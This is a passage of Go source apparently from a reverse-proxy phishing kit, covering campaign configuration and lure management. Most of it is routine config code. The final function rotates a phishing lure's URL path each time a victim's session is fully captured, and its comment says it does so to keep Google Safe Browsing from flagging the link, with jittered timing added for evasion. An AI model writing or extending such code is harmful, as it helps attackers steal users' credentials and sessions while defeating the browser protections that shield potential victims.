	}
	return campaignHost(cp, base)
}

// CampaignLinkSlug returns the path slug for a campaign link.
func CampaignLinkSlug(cp *Campaign, link *CampaignLink) string {
	if link != nil && strings.TrimSpace(link.Slug) != "" {
		return strings.ToLower(strings.TrimSpace(link.Slug))
	}
	if cp != nil {
		return strings.ToLower(strings.TrimSpace(cp.Slug))
	}
	return ""
}

func (c *Config) SetCampaign(cp *Campaign) error {
	if cp == nil {
		return fmt.Errorf("nil campaign")
	}
	cp.Slug = strings.ToLower(strings.TrimSpace(cp.Slug))
	if cp.Slug == "" {
		return fmt.Errorf("campaign slug is required")
	}
	c.campaignMu.Lock()
	defer c.campaignMu.Unlock()
	for i, old := range c.campaigns {
		if strings.ToLower(old.Slug) == cp.Slug {
			c.campaigns[i] = cp
			if c.cfg != nil {
				c.cfg.Set(CFG_CAMPAIGNS, c.campaigns)
				return c.cfg.WriteConfig()
			}
			return nil
		}
	}
	c.campaigns = append(c.campaigns, cp)
	if c.cfg != nil {
		c.cfg.Set(CFG_CAMPAIGNS, c.campaigns)
		return c.cfg.WriteConfig()
	}
	return nil
}

func (c *Config) DeleteCampaign(slug string) bool {
	slug = strings.ToLower(strings.TrimSpace(slug))
	c.campaignMu.Lock()
	defer c.campaignMu.Unlock()
	for i, cp := range c.campaigns {
		if strings.ToLower(cp.Slug) == slug {
			c.campaigns = append(c.campaigns[:i], c.campaigns[i+1:]...)
			if c.cfg != nil {
				c.cfg.Set(CFG_CAMPAIGNS, c.campaigns)
				_ = c.cfg.WriteConfig()
			}
			return true
		}
	}
	return false
}

// RotateAutolureForSession immediately rotates the autolure that served the
// given session. Called on full capture so the burned path is replaced before
// the next victim arrives, limiting Google ESB's ability to flag a persistent URL.
func (c *Config) RotateAutolureForSession(phishLure *Lure) {
	if phishLure == nil || !phishLure.AutoRotate {
		return
	}
	now := time.Now().Unix()
	for i, l := range c.lures {
		if l.AutoRotate && strings.EqualFold(l.Hostname, phishLure.Hostname) {
			oldPath := l.Path
			newPath := "/" + GenRandomString(8)
			l.Path = newPath
			if l.RotateInterval > 0 {
				l.NextRotate = now + l.RotateInterval
			} else {
				l.NextRotate = now + 2700 + rand.Int63n(2700)
			}
			if err := c.SetLure(i, l); err == nil {
				log.Info("[autolure] [%s] capture-triggered rotation: %s → %s", l.Phishlet, oldPath, newPath)
			}
			return
		}
	}
}
